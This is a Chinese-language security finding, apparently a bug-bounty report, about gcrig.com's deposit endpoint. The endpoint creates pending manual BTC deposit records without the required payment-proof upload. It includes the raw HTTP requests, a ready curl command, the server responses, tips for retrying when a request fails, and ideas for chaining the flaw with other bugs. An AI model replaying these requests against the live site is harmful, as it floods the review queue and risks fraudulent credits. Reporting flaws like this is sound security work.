# GCRIG 充值 Manual 网关（BTC）缺凭证仍建单

## 结论
`POST /account/user/deposit/now` 对 Manual/offline 网关（如 `gateway_code=BTC`）不强制要求
`manual_data[jpeg_jpg_png]` 付款凭证文件。完全不带文件时仍返回成功页并落库一条 Pending 充值单，
且交易 `Type` 从合法基线的 `Manual Deposit` 变为 `Deposit`。

## 前置条件
- 已注册 + 邮箱验证的普通用户会话（Cookie：`gcrig_session`、`XSRF-TOKEN`）
- 从 `/account/user/deposit` 取得的当前会话 `_token`
- 余额无需为 0 即可复现（实测余额 $5.00 未变）

## 复现步骤

### 0) 取表单与 CSRF
```http
GET /account/user/deposit HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```
回显：200 / 66327B；`<form action="https://gcrig.com/account/user/deposit/now" enctype="multipart/form-data">`，
含 `name="_token"`，以及 13 个 `gateway_code` 选项（BTC/USDT/ETH/TRON/...）。

### 1) 不带任何凭证文件提交 manual 网关
```http
POST /account/user/deposit/now HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>
Origin: https://gcrig.com
Referer: https://gcrig.com/account/user/deposit
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="_token"

<csrf>
------X
Content-Disposition: form-data; name="gateway_code"

BTC
------X
Content-Disposition: form-data; name="amount"

500
------X--
```
等价的 curl：
```bash
curl -s -i \
  -H "Cookie: gcrig_session=<REDACTED>" \
  -H "Origin: https://gcrig.com" \
  -H "Referer: https://gcrig.com/account/user/deposit" \
  -F "_token=<csrf>" \
  -F "gateway_code=BTC" \
  -F "amount=500" \
  https://gcrig.com/account/user/deposit/now
```
判据回显：`HTTP 200`（52496B）
```html
<title>GCRIG - Deposit Success</title>
<h4 class="gcrig-success-title">$ 500 Deposit Pending</h4>
... Transaction ID: TRX8XJJKD4CPQ
```

### 2) 回读交易确认已落库（关键判据）
```http
GET /account/user/transactions HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>
```
回显 200 / 77637B：
```
TRX8XJJKD4CPQ  Type Deposit      Gateway BTC  Status Pending  Credit + 500 USD
TRXPPU6G7I3BQ  Type Manual Deposit Gateway BTC Status Pending Credit + 500 USD   <- 带凭证合法基线
```
余额（before / after）：$5.00 / $5.00 —— 未入账。

### 3) 对照实验（证明差异来自「是否带文件」）
- 带文件：`-F "manual_data[jpeg_jpg_png]=@p.png"` → Type = `Manual Deposit`
- 不带文件：无 manual_data 字段 → 仍 200 成功，Type = `Deposit`
两者同为 Pending，说明差别只在建单侧的必填校验，而 Type 字段可当作「是否走了凭证流程」的服务端自证。

## 影响与边界
- 可批量生成无付款凭证的充值申请，污染审核队列；若审核侧只按单据审批不核附件，存在虚构入账风险。
- 本次所有单据停留 `Pending`，未观察到自动置 `Success` 或余额变动 —— 单点利用仅为业务逻辑缺陷，定级 low。
- 利用链价值：与 IDOR/越权等条目组合时，可作为「账号可自助制造资金单据」的一环。

## 失败时排查
- 419/422：`_token` 与 cookie 会话不配对，重新 GET 充值页。
- 3xx 回登录页：会话失效或邮箱未验证。
- `The manual_data field is required.`：站点已补校验，本条失效。
- amount 校验（空/负/超上下限）：先确定站点允许区间（实测 500 通过）。
